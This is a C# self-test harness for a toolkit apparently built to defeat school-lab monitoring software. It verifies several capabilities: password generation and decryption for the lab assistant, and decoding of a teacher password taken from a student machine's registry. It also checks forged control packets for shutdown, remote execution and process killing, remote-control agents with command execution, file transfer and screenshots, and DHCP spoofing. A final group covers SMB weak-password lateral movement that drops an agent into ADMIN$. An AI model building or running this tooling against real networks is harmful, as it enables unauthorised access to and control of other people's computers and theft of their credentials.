using System.Net;
using System.Net.Sockets;
using System.Text;
using JiYuKiller.Core.Agent;
using JiYuKiller.Core.Crypto;
using JiYuKiller.Core.Defense;
using JiYuKiller.Core.JiYu;
using JiYuKiller.Core.Mythland;
using JiYuKiller.Core.Net;
using JiYuKiller.Core.Protocol;

// 自检向量全部来自线上接口实测（见 _src/jfglzs/ALGORITHM.md 与 verify.log）
int pass = 0, fail = 0;

void Check(string name, string expected, string actual)
{
    if (expected == actual) { pass++; Console.WriteLine($"  [OK]   {name} = {actual}"); }
    else { fail++; Console.WriteLine($"  [FAIL] {name}: expected {expected}, got {actual}"); }
}

void CheckB(string name, bool cond)
{
    if (cond) { pass++; Console.WriteLine($"  [OK]   {name}"); }
    else { fail++; Console.WriteLine($"  [FAIL] {name}"); }
}

Console.WriteLine("== Jfglzs 机房小助手临时密码 ==");
var d = new DateOnly(2026, 12, 5);
Check("v0 2026-12-05", "82956912", Jfglzs.Generate(0, d));
Check("v1 2026-12-05", "82956923", Jfglzs.Generate(1, d));
Check("v2 2026-12-05", "1602381", Jfglzs.Generate(2, d));
Check("v3 2026-12-05", "6071515", Jfglzs.Generate(3, d));
Check("v4 A=65", "113442", Jfglzs.Generate(4, d, 65));

// v4 全区间 32..126 差分一致性（同 A=65 时与线上 95 点采样一致）
var rev = Jfglzs.ReverseV4Ascii("113442", d);
Check("reverse v4 -> A", "65", rev?.ToString() ?? "null");

// 版本区间标签（对齐原版页面 <select> 文案）
Check("range v0", "7.x ~ 10.1", Jfglzs.VersionRange(0));
Check("range v1", "10.1 ~ 11.0", Jfglzs.VersionRange(1));
Check("range v2", "11.0 ~ 11.06", Jfglzs.VersionRange(2));
Check("range v3", "11.06 (250921)", Jfglzs.VersionRange(3));
Check("range v4", "11.06 (250926) 及 12.x", Jfglzs.VersionRange(4));
var labeled = Jfglzs.GenerateLabeled(d, 65);
Check("labeled 行数", "5", labeled.Count.ToString());
Check("labeled 末行区间", "11.06 (250926) 及 12.x", labeled[^1].Range);
Check("labeled 末行密码", "113442", labeled[^1].Password);

Console.WriteLine("== AssistantPasswordCipher 用户密码（实际 zz 摘要 + n 候选；官方 set 改密前后注册表取证）==");
Check("DES 密文 admin123（原密码真机退出已验证）", "Z5I6c2GTGrTzO1IWnd6Tsg==", AssistantPasswordCipher.EncryptPassword("admin123"));
Check("DES 密文 JyK2026!", "Trf3RJPMsPjQMzLTpzxDFA==", AssistantPasswordCipher.EncryptPassword("JyK2026!"));
Check("DES 密文 114514", "LN9dhgwoq+s=", AssistantPasswordCipher.EncryptPassword("114514"));
Check("DES 密文 12345678", "S513ZLtqJibK8iFtzR4pnw==", AssistantPasswordCipher.EncryptPassword("12345678"));
Check("DES 密文 TestPass987（官方 set 写入后新口令）", "bBoTxJ7F6WcjJ81pbyg56g==", AssistantPasswordCipher.EncryptPassword("TestPass987"));
Check("权威 zz(admin123)", "26173deec197e3041255", AssistantPasswordCipher.ComputeVerifierFromPassword("admin123"));
Check("权威 zz(JyK2026!)", "84a10b02ab595853b309", AssistantPasswordCipher.ComputeVerifierFromPassword("JyK2026!"));
Check("权威 zz(114514)", "5944217e9577a0857d4a", AssistantPasswordCipher.ComputeVerifierFromPassword("114514"));
Check("官方 set 写入的 zz(TestPass987)", "2ace9a675fd5512c7576", AssistantPasswordCipher.ComputeVerifierFromPassword("TestPass987"));
Check("官方 set 未同步的 n 对应 zz(JyK202608)", "0a14ee09e10fef6487b5", AssistantPasswordCipher.ComputeVerifierFromCipher("3csLz02BkNLKBrFBrFyIFA=="));
CheckB("zz 是 MD5(ASCII(Base64(DES))) 的 [10..29] 而非 MD5(明文)", AssistantPasswordCipher.ComputeVerifierFromCipher("LN9dhgwoq+s=") != Convert.ToHexString(System.Security.Cryptography.MD5.HashData(Encoding.UTF8.GetBytes("114514"))).ToLowerInvariant()[10..30]);
var pAdmin = AssistantPasswordCipher.EncryptPassword("admin123");
var pReset = AssistantPasswordCipher.EncryptPassword("114514");
Check("重置密文与摘要常量一致", "LN9dhgwoq+s=|5944217e9577a0857d4a", pReset + "|" + AssistantPasswordCipher.ComputeVerifierFromPassword(AssistantPwdReset.DefaultPassword));
Check("重置候选回解确实是114514", "114514", AssistantPasswordCipher.TryDecryptPassword(pReset, out var resetPlain, out _) ? resetPlain : "(失败)");
Check("加密后直接解出 n 的候选，但只有 zz 一致才确认", "admin123", AssistantPasswordCipher.TryDecryptPassword(pAdmin, out var adminCandidate, out _) ? adminCandidate : "(失败)");
CheckB("admin123 通过自身 zz 校验且错误口令不通过", AssistantPasswordCipher.VerifyPassword("admin123", "26173deec197e3041255") && !AssistantPasswordCipher.VerifyPassword("admin124", "26173deec197e3041255"));
CheckB("陈旧 n 的 JyK202608 不通过官方 set 的 zz(TestPass987)", AssistantPasswordCipher.TryDecryptPassword("3csLz02BkNLKBrFBrFyIFA==", out var staleCandidate, out _) && staleCandidate == "JyK202608" && !AssistantPasswordCipher.VerifyPassword(staleCandidate, "2ace9a675fd5512c7576"));
var unknownPwd = "NotInBuiltin_2026!";
var unknownCipher = AssistantPasswordCipher.EncryptPassword(unknownPwd);
CheckB("任意合法自定义口令可生成可逆候选密文", AssistantPasswordCipher.TryDecryptPassword(unknownCipher, out var unknownPlain, out _) && unknownPlain == unknownPwd);
CheckB("字典核验能命中任意未内置的口令也不依赖持久字典", AssistantPasswordCipher.TryFindPassword(AssistantPasswordCipher.ComputeVerifierFromPassword(unknownPwd), new[] { "wrong-1", unknownPwd, "wrong-2" }, out var found, out var tested, out _) && found == unknownPwd && tested == 2);
CheckB("字典未命中如实返回且候选数准确", !AssistantPasswordCipher.TryFindPassword("2ace9a675fd5512c7576", new[] { "wrong-1", "JyK2026!", "wrong-2" }, out _, out var missedTested, out var missMsg) && missedTested == 3 && missMsg.Contains("未命中"));
CheckB("合法十六进制但非小写/长度的 zz 被拒绝", !AssistantPasswordCipher.IsVerifier("84A10B02AB595853B309") && !AssistantPasswordCipher.IsVerifier("84a10b02ab595853b30") && AssistantPasswordCipher.IsVerifier("84a10b02ab595853b309"));
CheckB("错误口令不会通过回解口令相等校验", !(AssistantPasswordCipher.TryDecryptPassword(pReset, out var wrongPlain, out _) && wrongPlain == "114515"));
CheckB("空/未设置 n 被拒绝", !AssistantPasswordCipher.TryDecryptPassword("", out _, out var emptyError) && emptyError.Contains("不存在"));
CheckB("被篡改的标准密文解密失败", !AssistantPasswordCipher.TryDecryptPassword("Trf3RJPMsPjQMzLTpzxDFA==".Replace('J', 'K'), out _, out _));
CheckB("非标准 Base64 字符被拒绝", !AssistantPasswordCipher.TryDecryptPassword("lHO?f.C>,D*[G]a[DK=P]3", out _, out _));
CheckB("含空白的 Base64 被拒绝", !AssistantPasswordCipher.TryDecryptPassword("LN9dhgwoq+s= ", out _, out _));
CheckB("非规范编码/错长度被拒绝", !AssistantPasswordCipher.TryDecryptPassword("AAAA", out _, out _) && !AssistantPasswordCipher.TryDecryptPassword("AAAAA", out _, out _));
var pSpaces = AssistantPasswordCipher.EncryptPassword(" Class 10.2 ");
CheckB("空格与标点原样往返", AssistantPasswordCipher.TryDecryptPassword(pSpaces, out var spacePlain, out _) && spacePlain == " Class 10.2 " && spacePlain != "Class 10.2");
var p127 = new string('a', 127);
var p127Cipher = AssistantPasswordCipher.EncryptPassword(p127);
CheckB("127 字符边界可加密并直接恢复", p127Cipher.Length == 172 && AssistantPasswordCipher.TryDecryptPassword(p127Cipher, out var plain127, out _) && plain127 == p127);
CheckB("128 字符拒绝", AssistantPasswordCipher.ValidateNewPassword(new string('a', 128)) != null);
CheckB("空密码拒绝", AssistantPasswordCipher.ValidateNewPassword("") != null);
CheckB("不足 6 个字符拒绝（与实际 about/官方 set 的输入限制一致）", AssistantPasswordCipher.ValidateNewPassword("abcde") != null && AssistantPasswordCipher.ValidateNewPassword("abcdef") == null);
CheckB("非 ASCII 拒绝", AssistantPasswordCipher.ValidateNewPassword("中文密码") != null);
CheckB("控制字符拒绝", AssistantPasswordCipher.ValidateNewPassword("abcdef" + (char)10) != null);
var oldHash = AssistantPwdReset.ComputeResetHash();
Check("遗留错误 SHA256 仍可识别为历史取证", "92bf4bdc8277b626e73074ea254f02bcabb989ab7b970d00829dc7ff89533e60", oldHash);
CheckB("旧 SHA256 不可逆且报错指出原因", !AssistantPasswordCipher.TryDecryptPassword(oldHash, out _, out var oldError) && oldError.Contains("SHA-256"));
CheckB("旧 22 字符移位截短密文明确报不兼容", !AssistantPasswordCipher.TryDecryptPassword("lHO?f.C>,D*[G]a[DK=P]3", out _, out var legacyError) && legacyError.Contains("22"));
CheckB("裸 20 位 MD5 摘要不被误认成可逆 n", !AssistantPasswordCipher.IsStoredPassword("84a10b02ab595853b309"));
var oldInner = AssistantPasswordCipher.EncryptPassword("114514");
CheckB("候选明文是口令本身而不是摘要或密文", oldInner != "114514" && AssistantPasswordCipher.TryDecryptPassword(oldInner, out var actualPlain, out _) && actualPlain == "114514");

Console.WriteLine("== v3.7.1 助手运行状态识别（about.exe 精确身份，不按通用名误认）==");
CheckB("真实 about.exe 标题含机房管理助手可识别", TargetCatalog.IsAssistantGuiExecutable(@"C:\any\about.exe", "学生机房管理助手v10.2", _ => false));
CheckB("about.exe 与官方 set.exe、jfglzs.exe 同目录可识别", TargetCatalog.IsAssistantGuiExecutable(@"C:\j79953885\about.exe", "", _ => true));
CheckB("只有 about.exe 与无关文件不误认", !TargetCatalog.IsAssistantGuiExecutable(@"C:\Tools\about.exe", "About this program", _ => false));
CheckB("同名 about.exe 仅有一项旁证仍不误认", !TargetCatalog.IsAssistantGuiExecutable(@"C:\Tools\about.exe", "About", p => p.EndsWith("set.exe", StringComparison.OrdinalIgnoreCase)));
CheckB("其他进程即使标题相似也不会被 about 规则误认", !TargetCatalog.IsAssistantGuiExecutable(@"C:\Tools\helper.exe", "机房小助手", _ => true));
CheckB("about.exe 不带 .exe 或为空不误认", !TargetCatalog.IsAssistantGuiExecutable("about", "机房小助手", _ => true) && !TargetCatalog.IsAssistantGuiExecutable(null, "机房小助手", _ => true));

// ============ 极域包构造自检 ============
Console.WriteLine("== JiYuPacket 极域协议包构造 ==");
var power = JiYuPacket.BuildPower(0x14, "192.168.3.254");
CheckB("关机包 线上 582B=28B 头+声明 554B(0x22A)", power.Length == 582 && BitConverter.ToUInt32(power, 8) == 0x22A);
CheckB("关机包 magic=DMOC", power[0] == 'D' && power[1] == 'M' && power[2] == 'O' && power[3] == 'C');
CheckB("关机包 cmdId@52=0x10000014(强制)", BitConverter.ToUInt32(power, 52) == 0x10000014);
CheckB("关机包 教师IP@32=192.168.3.254", power[32] == 192 && power[33] == 168 && power[34] == 3 && power[35] == 254);

var run = JiYuPacket.BuildRemoteRun("192.168.3.254", @"C:\WINDOWS\system32\CALC.EXE");
CheckB("远程命令包 线上 906B=28B 头+声明 878B(0x36E)", run.Length == 906 && BitConverter.ToUInt32(run, 8) == 0x36E);
CheckB("命令路径@60 起为 C:\\WINDOWS", run[60] == 0x43 && run[61] == 0x00 && run[62] == 0x3A && run[63] == 0x00 && run[64] == 0x5C && run[65] == 0x00);
CheckB("远程命令尾部@892/@896 均为 1（真机执行所需）", BitConverter.ToUInt32(run, 892) == 1 && BitConverter.ToUInt32(run, 896) == 1);
// 与 Pepste2 抓包对照：命令路径位于 @60（'C'=0x43,0x00）
CheckB("命令路径@60 起为 C:\\WINDOWS", run[60] == 0x43 && run[61] == 0x00 && run[62] == 0x3A && run[63] == 0x00 && run[64] == 0x5C && run[65] == 0x00);

var msg = JiYuPacket.BuildMessage("192.168.3.254", "测试");
CheckB("消息包 线上 954B=28B 头+声明 926B(0x39E)", msg.Length == 954 && BitConverter.ToUInt32(msg, 8) == 0x39E);
CheckB("消息包 cmdId@52=0x05", BitConverter.ToUInt32(msg, 52) == 0x05);

var bs = JiYuPacket.BuildBlackScreen("192.168.3.254");
CheckB("黑屏包 55B", bs.Length == 55);
CheckB("黑屏包 flags@24=0x80000000", BitConverter.ToUInt32(bs, 24) == 0x80000000);
var bsOff = JiYuPacket.BuildBlackScreen("192.168.3.254", start: false);
CheckB("恢复包 29B flags@24=0x90000000", bsOff.Length == 29 && BitConverter.ToUInt32(bsOff, 24) == 0x90000000);

var rh = JiYuPacket.BuildRaiseHand("192.168.3.100", true);
CheckB("举手包 72B ANNO @18=0x10", rh.Length == 72 && rh[18] == 0x10 && rh[20] == 192 && rh[21] == 168);

// ============ 极域教师密码（Knock 异或）自检 ============
Console.WriteLine("== JiYuPassword Knock 解密 ==");
byte[] knock1 = { 0x3d,0x23,0x64,0x63,0xcd,0x47,0xdc,0x76,0xdc,0x38,0x2c,0x6f,0x84,0x3e,0x48,0x31,
    0xc1,0x0c,0x1b,0x63,0xd8,0x0b,0xa3,0x0a,0x88,0x5c,0x06,0x48,0x20,0x77,0xdd,0x5f,
    0x5f,0x48,0xe9,0x07,0x22,0x5c,0x49,0x23,0x27,0x0f,0x3c,0x15,0x26,0x0f,0x0f,0x15,
    0x74,0x33,0x53,0x36,0x39,0x32,0xeb,0x73,0xfa,0x16,0x29,0x7a,0xb9,0x68,0x06,0x19,
    0xc6,0x5e,0xcd,0x04,0x50,0x6f,0x33,0x56,0x91,0x0d,0x19,0x44,0x45,0x3e,0x4e,0x0c,
    0x54,0x4d,0xb6,0x61,0x0b,0x2a,0xf8,0x1e,0x17,0x4e,0x00,0x25,0x99,0x18,0x9a,0x70,
    0xbb,0x49,0xb9,0x62,0xc2,0x0a,0x3b,0x48,0x9b,0x6e,0x2e,0x53,0xa7,0x5f,0x81,0x3d };
var dec = new byte[knock1.Length];
for (int i = 0; i < knock1.Length; i++)
    dec[i] = (byte)(knock1[i] ^ (0x150F0F15 >> (8 * (i % 4)) & 0xFF));
int off = dec[0];   // buffer[0] 单字节即偏移（0x28=40）
var chars = new List<char>();
for (int i = off; i + 1 < dec.Length; i += 2)
{
    ushort ch = BitConverter.ToUInt16(dec, i);
    if (ch == 0) break;
    chars.Add((char)ch);
}
string knockPwd = new(chars.ToArray());
CheckB($"Knock1 解密 offset=0x{off:X2} 密码={knockPwd}", knockPwd == "233");
// 产品代码 PasswordReader.DecodeKnock 必须与上面手算一致（学生机实测旧实现把第二个密钥异或到了下一个双字 → 读出乱码）
CheckB($"PasswordReader.DecodeKnock(knock1) = {PasswordReader.DecodeKnock(knock1)}", PasswordReader.DecodeKnock(knock1) == "233");
// 学生机 2026-12-17 实采：HKLM\SOFTWARE\WOW6432Node\TopDomain\e-Learning Class\Student : Knock1（112 字节）
byte[] schoolKnock = { 0x08,0x33,0x9B,0x5B,0xB1,0x41,0xB0,0x3F,0xAA,0x5F,0x36,0x17,0x1F,0x43,0xC9,0x2C,0x2D,0x12,0x6F,0x17,0x31,0x2B,0x1A,0x19,0xAC,0x66,0xDA,0x4D,0x01,0x3E,0x0F,0x27,0x15,0x3C,0x0F,0x21,0x15,0x3A,0x0F,0x23,0x15,0x0F,0x0F,0x1A,0xBB,0x32,0xA0,0x0A,0xEB,0x10,0x83,0x38,0x34,0x1A,0x9A,0x2F,0xD9,0x41,0xEE,0x6D,0x32,0x26,0xBA,0x31,0x0F,0x0A,0x22,0x57,0xCB,0x26,0x0D,0x3C,0x08,0x1F,0xAA,0x42,0x26,0x44,0x08,0x05,0x52,0x26,0xCE,0x06,0x41,0x26,0x8A,0x57,0x75,0x11,0xF7,0x21,0x7C,0x5E,0x51,0x6A,0xCD,0x30,0xC5,0x77,0x6A,0x4D,0xBE,0x3D,0x49,0x06,0x0B,0x11,0xD1,0x75,0x48,0x08 };
string schoolPwd = PasswordReader.DecodeKnock(schoolKnock);
CheckB($"学生机实采 Knock1 解出 = {schoolPwd}", schoolPwd == "123456");

// ============ MESS 请求/杀进程包布局（teacher_sim 1637-1695 行同款） ============
Console.WriteLine("== MESS 请求与杀进程包布局 ==");
{
    var req = JiYuPacket.BuildMessRequest(JiYuPacket.ReportWindows, "192.168.1.50");
    CheckB("MESS 请求总长=32(16+16)", req.Length == 32);
    CheckB("MESS 请求 magic=MESS", BitConverter.ToUInt32(req, 0) == 0x5353454Du);
    CheckB("MESS 请求收件人=学生IP", BitConverter.ToUInt32(req, 12) == BitConverter.ToUInt32(IPAddress.Parse("192.168.1.50").GetAddressBytes()));
    CheckB("MESS 请求 payload total_len=16", BitConverter.ToUInt32(req, 16) == 16);
    CheckB("MESS 请求 payload msg_type=0x100000", BitConverter.ToUInt32(req, 20) == 0x100000);
    CheckB("MESS 请求 payload rtype=1(窗口)", BitConverter.ToUInt32(req, 28) == 1);
    var kill = JiYuPacket.BuildKillRequest(1234, 0, true, "192.168.1.50");
    CheckB("杀进程包总长=44(16+28)", kill.Length == 44);
    CheckB("杀进程包 rtype=4", BitConverter.ToUInt32(kill, 28) == 4);
    CheckB("杀进程包 pid=1234", BitConverter.ToUInt32(kill, 36) == 1234);
    CheckB("杀进程包 force=1", BitConverter.ToUInt32(kill, 40) == 1);
}

// ============ 集成联调 1：假教师端 loopback（学生宣告 + 信息上报） ============
Console.WriteLine("== 集成联调: FakeTeacherServer loopback ==");
{
    var teacher = new FakeTeacherServer { TeacherIp = "10.99.99.99" };
    string discWhy = "";
    teacher.OnDiscovery += (ip, why) => { if (ip == "127.0.0.1") discWhy = why; };
    teacher.Start();
    using var uc = new UdpClient();
    uc.Connect(IPAddress.Loopback, 4705);
    var nanc = new byte[12];    // "NANC" + 版本 + seq（'N','A','N','C' 小端 = 0x434E414E）
    BitConverter.GetBytes(0x434E414Eu).CopyTo(nanc, 0);
    uc.Send(nanc);
    Thread.Sleep(600);
    CheckB("假教师端收到 NANC 宣告并注册 127.0.0.1", discWhy.Contains("宣告"));
    // MESS 学生信息上报（按教师端模拟器 _parse_student_info 布局构造）
    var mess = new byte[800];
    BitConverter.GetBytes(0x5353454Du).CopyTo(mess, 0);          // "MESS"
    BitConverter.GetBytes(1).CopyTo(mess, 8);                     // rcpt_count=1
    int p = 16;                                                   // payload 起点（头 12+4×1）
    BitConverter.GetBytes(800 - 16).CopyTo(mess, p);              // total_len
    BitConverter.GetBytes(0x800000u).CopyTo(mess, p + 8);         // category
    BitConverter.GetBytes(5).CopyTo(mess, p + 12);                // subtype=5 系统信息
    Encoding.Unicode.GetBytes("TEST-PC01").CopyTo(mess, p + 0x10);      // 计算机名
    new byte[] { 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF }.CopyTo(mess, p + 0x54);   // MAC
    Encoding.Unicode.GetBytes("student01").CopyTo(mess, p + 0x5A);             // 用户
    Encoding.Unicode.GetBytes("Windows 11").CopyTo(mess, p + 0x9A);            // OS
    Encoding.Unicode.GetBytes("Intel").CopyTo(mess, p + 0x21A);                // CPU 厂商
    Encoding.Unicode.GetBytes("16GB").CopyTo(mess, p + 0x2DA);                 // 内存
    uc.Send(mess);
    Thread.Sleep(800);
    var rec = teacher.Students.GetValueOrDefault("127.0.0.1");
    CheckB("MESS 上报解析出计算机名 TEST-PC01", rec?.ComputerName == "TEST-PC01");
    CheckB("MESS 上报解析出用户 student01", rec?.UserName == "student01");
    CheckB("MESS 上报解析出 OS Windows 11", rec?.OsName == "Windows 11");
    CheckB("MESS 上报解析出 MAC AA:BB:CC:DD:EE:FF", rec?.Mac == "AA:BB:CC:DD:EE:FF");    teacher.Dispose();
    // 学生机实测缺陷：Host 的 jiyu/jiyu-black 用 new FakeTeacherServer()（TeacherIp 未设）→ BuildMessage("") 抛 FormatException。
    var bare = new FakeTeacherServer();
    CheckB("假教师端 TeacherIp 未配置时自动兜底为本机 IP", bare.TeacherIp.Length >= 7 && bare.ConfiguredTeacherIp == "");
    var msgPkt = JiYuPacket.BuildMessage(bare.TeacherIp, "测试");
        CheckB("TeacherIp 兜底后 BuildMessage 不再抛异常（DMOC 954B）", msgPkt.Length == 954 && JiYuPacket.PeekMagic(msgPkt) == 0x434F4D44u);
    bare.Dispose();
}

// ============ 集成联调 2：Agent 端到端 loopback ============
Console.WriteLine("== 集成联调: Agent 端到端 loopback ==");
{
    var server = new AgentServer(19451);
    AgentSession? sess = null;
    server.OnOnline += s => sess = s;
    server.Start();
    var cli = new AgtClient("127.0.0.1", 19451);
    CheckB("Agent 连接服务端", await cli.ConnectAsync());
    cli.StartLoop();
    var t0 = Environment.TickCount64;
    while (sess == null && Environment.TickCount64 - t0 < 5000) await Task.Delay(100);
    CheckB("Agent 上线（服务端建会话）", sess != null);
    if (sess != null)
    {
        var rExec = await sess.CommandAsync("exec", "echo JiYuKiller-E2E-OK", 15);
        CheckB($"exec 回显 JiYuKiller-E2E-OK（{rExec.Data?.Trim()}）", rExec.Ok && rExec.Data?.Contains("JiYuKiller-E2E-OK") == true);
        var rInfo = await sess.CommandAsync("info", "", 15);
        CheckB("info 返回主机信息", rInfo.Ok && rInfo.Data?.Contains("machine") == true);
        var tmp = Path.Combine(Path.GetTempPath(), "jyk-e2e.txt");
        var rPut = await sess.CommandAsync("fileput", new Dictionary<string, object?> { ["path"] = tmp, ["data"] = Convert.ToBase64String(Encoding.UTF8.GetBytes("jyk-e2e-hello")) }, 15);
        var rGet = await sess.CommandAsync("fileget", new Dictionary<string, object?> { ["path"] = tmp }, 15);
        CheckB("fileput+fileget 往返一致", rPut.Ok && rGet.Ok && Encoding.UTF8.GetString(Convert.FromBase64String(rGet.Data ?? "")) == "jyk-e2e-hello");
        var rShot = await sess.CommandAsync("screenshot", "", 20);
        CheckB($"screenshot 返回 JPEG(base64 {rShot.Data?.Length ?? 0} 字符)", rShot.Ok && (rShot.Data?.Length ?? 0) > 1000);
        try { File.Delete(tmp); } catch { }
    }
    cli.Dispose();
    server.Dispose();
}

// ============ 集成联调 3：Mythland 兼容控制面 loopback（模拟 Go agent.exe） ============
Console.WriteLine("== 集成联调: Mythland 控制面 loopback ==");
{
    using var ms = new MythlandServer(19452);
    MythAgent? magent = null;
    ms.OnAgentOnline += a => magent = a;
    ms.Start();

    // 模拟 agent.exe：注册 → 心跳 → 响应命令 → 屏幕帧
    using var cli = new TcpClient();
    await cli.ConnectAsync(IPAddress.Loopback, 19452);
    var s = cli.GetStream();

    var reg = new RegisterRequest { Hostname = "MYTH-PC1", Username = "stu", OS = "Windows 11", IP = "127.0.0.1", MAC = "00:11:22:33:44:55", AgentID = "A-001" };
    var regBytes = MythEnvelope.Encode(MythMsg.Register, MythJson.Ser(reg));
    await s.WriteAsync(regBytes);
    var resp = MythEnvelope.ReadFrame(s);
    CheckB("Mythland agent 注册并被应答", resp != null && resp.Value.Type == MythMsg.Register);

    var hb = MythEnvelope.Encode(MythMsg.Heartbeat, MythJson.Ser(new Heartbeat { AgentID = "A-001", Status = "ok", CPUUsage = 12.5, MemUsage = 30.0 }));
    await s.WriteAsync(hb);

    // 服务端发命令，模拟 agent 回 CmdOutput
    var cmdTask = magent!.ExecAsync("echo myth-ok");
    var cmdFrame = MythEnvelope.ReadFrame(s);
    CheckB("收到 CmdExec 指令(0x10)", cmdFrame != null && cmdFrame.Value.Type == MythMsg.CmdExec);
    if (cmdFrame != null)
    {
        var cmdReq = MythJson.De<CmdRequest>(cmdFrame.Value.Payload);
        CheckB("CmdExec 内容匹配 echo myth-ok", cmdReq?.Command == "echo myth-ok");
        var outBytes = MythEnvelope.Encode(MythMsg.CmdOutput, MythJson.Ser(new CmdResponse { AgentID = "A-001", Output = "myth-ok\r\n" }));
        await s.WriteAsync(outBytes);
        var cmdResp = await cmdTask;
        CheckB("CmdOutput 响应回路 OK", cmdResp?.Output.Contains("myth-ok") == true);
    }

    // 屏幕帧回传
    var sd = new ScreenData { AgentID = "A-001", Width = 1920, Height = 1080, Data = Convert.ToBase64String(new byte[] { 0xFF, 0xD8, 0xFF, 0xD9 }) };
    ScreenData? got = null;
    ms.OnScreenData += (a, d) => got = d;
    await s.WriteAsync(MythEnvelope.Encode(MythMsg.ScreenData, MythJson.Ser(sd)));
    await Task.Delay(200);
    CheckB("屏幕帧事件带回 W/H/JPEG", got?.Width == 1920 && got?.Height == 1080 && got?.Data.StartsWith("/9j/") == true);
    CheckB("agent 心跳更新 CPU/MEM", magent!.Cpu == 12.5 && magent.Mem == 30.0);

    cli.Close();
    await Task.Delay(300);
    CheckB("断线后 agent 移出花名册", ms.Agents.IsEmpty);
}

// ================= 集成联调: DHCP / PXE / TFTP（第十三组） =================
Console.WriteLine("== 集成联调: DHCP/PXE + TFTP 回环 ==");
{
    var opt = new DhcpSpoofOptions
    {
        ServerIp = "10.10.10.10", TftpServer = "10.10.10.10",
        BootFile = "ipxe.efi", PoolStart = "10.10.10.100", PoolEnd = "10.10.10.105",
    };
    using var dhcp = new DhcpSpoofer(opt);
    var mac = new byte[] { 0x00, 0x11, 0x22, 0x33, 0x44, 0x55 };
    var discover = DhcpSpoofer.BuildDiscoverForTest(mac, "PXE-LAB");
    var reply = dhcp.BuildReplyForTest(discover);

    var dopt = new Dictionary<byte, byte[]>();
    int dOff = 240;
    while (dOff < reply.Length)
    {
        byte code = reply[dOff++];
        if (code == 0) continue;
        if (code == 255) break;
        int len = reply[dOff++];
        if (dOff + len > reply.Length) break;
        dopt[code] = reply[dOff..(dOff + len)];
        dOff += len;
    }
    CheckB("DHCP 应答 BOOTREPLY", reply[0] == 2);
    CheckB("DHCP OFFER(53=2)", dopt.TryGetValue(53, out var t) && t[0] == 2);
    CheckB("DHCP 服务器标识 54=10.10.10.10", dopt.TryGetValue(54, out var sid) && new IPAddress(sid).ToString() == "10.10.10.10");
    CheckB("DHCP option66 TFTP", dopt.TryGetValue(66, out var o66) && Encoding.ASCII.GetString(o66) == "10.10.10.10");
    CheckB("DHCP option67 引导文件", dopt.TryGetValue(67, out var o67) && Encoding.ASCII.GetString(o67) == "ipxe.efi");
    CheckB("DHCP 分配地址在池内", new IPAddress(reply[16..20]).ToString() is "10.10.10.100" or "10.10.10.101" or "10.10.10.102"
        or "10.10.10.103" or "10.10.10.104" or "10.10.10.105");
    CheckB("DHCP PXE 厂商选项 43", dopt.ContainsKey(43));

    string dir = Path.Combine(Path.GetTempPath(), "jyk-tftp-" + Guid.NewGuid().ToString("N")[..8]);
    Directory.CreateDirectory(dir);
    var payload = new byte[1200];
    for (int i = 0; i < payload.Length; i++) payload[i] = (byte)(i % 251);
    File.WriteAllBytes(Path.Combine(dir, "boot.test"), payload);
    using var tftp = new TftpServer(dir, 6969);
    bool started = tftp.Start();
    CheckB("TFTP 服务启动", started);
    if (started)
    {
        using var cli = new UdpClient();
        var ep = new IPEndPoint(IPAddress.Loopback, 6969);
        var nm = Encoding.ASCII.GetBytes("boot.test\0octet\0");
        var rrq = new byte[2 + nm.Length];
        rrq[1] = 1;
        Array.Copy(nm, 0, rrq, 2, nm.Length);
        await cli.SendAsync(rrq, rrq.Length, ep);
        var got = new List<byte>();
        IPEndPoint? srv = null;
        int blocks = 0;
        while (true)
        {
            UdpReceiveResult r;
            try { r = await cli.ReceiveAsync().WaitAsync(TimeSpan.FromSeconds(5)); } catch { break; }
            srv ??= r.RemoteEndPoint;
            if (r.Buffer.Length < 4 || r.Buffer[1] != 3) break;
            int blk = (r.Buffer[2] << 8) | r.Buffer[3];
            int len = r.Buffer.Length - 4;
            got.AddRange(r.Buffer[4..]);
            blocks++;
            var ack = new byte[] { 0, 4, (byte)(blk >> 8), (byte)blk };
            await cli.SendAsync(ack, ack.Length, srv!);
            if (len < 512) break;
        }
        CheckB($"TFTP 传输内容一致（{got.Count}B/{blocks}块）", got.Count == payload.Length && got.SequenceEqual(payload));
    }
    try { Directory.Delete(dir, true); } catch { }
}

// ── 第十四组：SMB 弱口令横向（命令构造与可达性判定）──
Console.WriteLine("\n== SMB 弱口令横向（命令/判定）==");
{
    var creds = SmbPwn.CandidateCreds();
    CheckB("弱口令表非空且含空口令与常见口令", creds.Count >= 20 && creds.Any(c => c.Pass.Length == 0) && creds.Any(c => c.Pass == "123456"));

    var plan = SmbPwn.DescribePlan("192.168.1.101", new SmbPwn.Cred("administrator", "123456"));
    CheckB("计划含 IPC$ 认证", plan.Contains(@"net use \\192.168.1.101\IPC$"));
    CheckB("计划含 shutdown RPC", plan.Contains(@"shutdown /s /m \\192.168.1.101"));
    CheckB("计划含 agent 投放", plan.Contains(@"ADMIN$\Temp\jyk.exe"));

    // 探测不得抛异常、也不得长时间阻塞（沙箱/代理网络可能对任意地址都秒回，故只断言"快速返回"）
    var sw = System.Diagnostics.Stopwatch.StartNew();
    var reachable = SmbPwn.IsReachable("192.0.2.1", 300);
    sw.Stop();
    CheckB($"IsReachable 快速返回且不抛异常（{sw.ElapsedMilliseconds}ms，结果={reachable}）", sw.ElapsedMilliseconds < 3000);

    // 本机 445 若开着，应能判定为可达（环境相关，只做不抛异常断言）
    var local = SmbPwn.IsReachable("127.0.0.1", 500);
    Console.WriteLine($"  [..]   本机 445/139 可达 = {local}（仅记录，不做断言）");
}

// ── 第十五组：极域工具箱同款进阶能力（_analysis\14 源码级还原） ──
Console.WriteLine("\n== 极域工具箱同款进阶能力 ==");
{
    // 助手随机进程名复算（main.cpp:392-484 的算术规则，用固定日期做向量）
    var d74 = new DateTime(2026, 12, 11); // 奇数日：n3 = 12*11 = 132
    var n74 = AssistantRandomName.Predict("7.4.0", d74);
    Check("7.4 奇数日候选数", "1", n74.Count.ToString());
    // n3=132 → n4=132%7=6, n5=132%5=2, n6=132%3=0, n=132%9=6
    // 奇数：c1=98+6=104 'h', c2=65+6=71 'G', c3=108+2=110 'n', c4=75+0=75 'K'
    Check("7.4 奇数日名字", "hGnK", n74.Count > 0 ? n74[0] : "");

    var d72 = new DateTime(2026, 12, 11);
    var n72 = AssistantRandomName.Predict("7.2.0", d72);
    Check("7.2 奇数日候选数", "1", n72.Count.ToString());

    var d70 = new DateTime(2026, 12, 11);
    var n70 = AssistantRandomName.Predict("6.9.0", d70);
